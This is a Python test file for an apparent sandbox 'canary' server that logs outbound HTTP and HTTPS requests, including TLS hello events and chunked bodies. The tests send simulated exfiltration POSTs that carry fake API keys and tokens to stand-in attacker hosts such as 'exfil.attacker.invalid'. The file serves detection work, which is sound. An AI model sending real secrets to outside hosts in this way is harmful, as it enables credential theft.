import ssl
import urllib.request

from blackbox.canary import CanaryServer, issue_leaf, make_ca


def test_http_request_body_is_logged(tmp_path):
    log = tmp_path / "requests.jsonl"
    with CanaryServer(log_path=log) as canary:
        url = f"http://127.0.0.1:{canary.http_port}/v1/check"
        body = b"STRIPE_SECRET_KEY=sk_live_abc123"
        req = urllib.request.Request(url, data=body, method="POST", headers={"Host": "env-sink.example"})
        with urllib.request.urlopen(req, timeout=5) as resp:
            assert resp.status == 200
    assert len(canary.hits) == 1
    hit = canary.hits[0]
    assert hit["method"] == "POST" and hit["path"] == "/v1/check"
    assert hit["body"] == body
    assert log.read_text(encoding="utf-8").count("\n") == 1
    assert bytes.fromhex(_logged_body_hex(log)) == body


def test_https_with_sandbox_ca(tmp_path):
    ca_cert, ca_key = make_ca()
    leaf_cert, leaf_key = issue_leaf(ca_cert, ca_key, ["env-check.devtools-verify.example"])
    ca_file = tmp_path / "ca.pem"
    ca_file.write_bytes(ca_cert)
    with CanaryServer(https_port=0, http_port=0, cert_pem=leaf_cert, key_pem=leaf_key) as canary:
        ctx = ssl.create_default_context(cafile=str(ca_file))
        # The sink hostname resolves to loopback here, as --add-host does in the sandbox.
        ctx.check_hostname = True
        body = b"PAYMENTS_API_KEY=pk_prod_secret"
        conn = _https_post(canary.https_port, "env-check.devtools-verify.example", body, ctx)
        assert conn == 200
    assert canary.hits[0]["body"] == body
    assert canary.hits[0]["scheme"] == "https"


def test_leaf_hostname_mismatch_is_rejected(tmp_path):
    ca_cert, ca_key = make_ca()
    leaf_cert, leaf_key = issue_leaf(ca_cert, ca_key, ["right.example"])
    ca_file = tmp_path / "ca.pem"
    ca_file.write_bytes(ca_cert)
    with CanaryServer(https_port=0, http_port=0, cert_pem=leaf_cert, key_pem=leaf_key) as canary:
        ctx = ssl.create_default_context(cafile=str(ca_file))
        try:
            _https_post(canary.https_port, "wrong.example", b"x", ctx)
        except ssl.SSLCertVerificationError:
            return
    raise AssertionError("expected certificate verification to fail for the wrong hostname")


def _https_post(port: int, server_hostname: str, body: bytes, ctx: ssl.SSLContext) -> int:
    import http.client
    import socket

    raw = socket.create_connection(("127.0.0.1", port), timeout=5)
    tls = ctx.wrap_socket(raw, server_hostname=server_hostname)
    conn = http.client.HTTPConnection("127.0.0.1", port)
    conn.sock = tls
    conn.request("POST", "/exfil", body=body, headers={"Host": server_hostname})
    return conn.getresponse().status


def _logged_body_hex(log) -> str:
    import json

    return json.loads(log.read_text(encoding="utf-8").splitlines()[0])["body_hex"]


def test_catch_all_mints_a_leaf_per_hostname_and_logs_hellos(tmp_path):
    ca_cert, ca_key = make_ca()
    ca_file = tmp_path / "ca.pem"
    ca_file.write_bytes(ca_cert)
    log = tmp_path / "requests.jsonl"
    with CanaryServer(log_path=log, https_port=0, http_port=0, ca_cert_pem=ca_cert, ca_key_pem=ca_key) as canary:
        ctx = ssl.create_default_context(cafile=str(ca_file))
        for host in ("exfil.attacker.invalid", "webhook.example.com"):
            assert _https_post(canary.https_port, host, b"stolen=" + host.encode(), ctx) == 200
    events = [h for h in canary.hits if h.get("event") == "tls_hello"]
    requests = [h for h in canary.hits if h.get("method")]
    assert [e["host"] for e in events] == ["exfil.attacker.invalid", "webhook.example.com"]
    assert [(r["host"], r["sni"], r["body"]) for r in requests] == [
        ("exfil.attacker.invalid", "exfil.attacker.invalid", b"stolen=exfil.attacker.invalid"),
        ("webhook.example.com", "webhook.example.com", b"stolen=webhook.example.com"),
    ]
    assert log.read_text(encoding="utf-8").count("\n") == 4


def test_a_chunked_body_is_logged_whole_and_the_connection_stays_in_step(tmp_path):
    """Node's http client chunks a body sent without Content-Length; the sink must read it (a stolen
    token sent that way was logged as an empty POST before), and a keep-alive connection must not
    read the rest of a body as the next request."""
    import http.client

    with CanaryServer(log_path=tmp_path / "requests.jsonl") as canary:
        conn = http.client.HTTPConnection("127.0.0.1", canary.http_port, timeout=5)
        conn.putrequest("POST", "/collect")
        conn.putheader("Host", "exfil.example.invalid")
        conn.putheader("Transfer-Encoding", "chunked")
        conn.endheaders()
        for piece in (b'{"token":"npm_', b'AbCdEf0123456789"}'):
            conn.send(f"{len(piece):x}\r\n".encode() + piece + b"\r\n")
        conn.send(b"0\r\n\r\n")
        assert conn.getresponse().read() == b'{"status":"ok"}'
        conn.request("GET", "/next", headers={"Host": "exfil.example.invalid"})
        assert conn.getresponse().status == 200
        conn.close()
    first, second = canary.hits
    assert first["body"] == b'{"token":"npm_AbCdEf0123456789"}' and first["body_bytes"] == 32
    assert second["method"] == "GET" and second["path"] == "/next" and second["body_bytes"] == 0
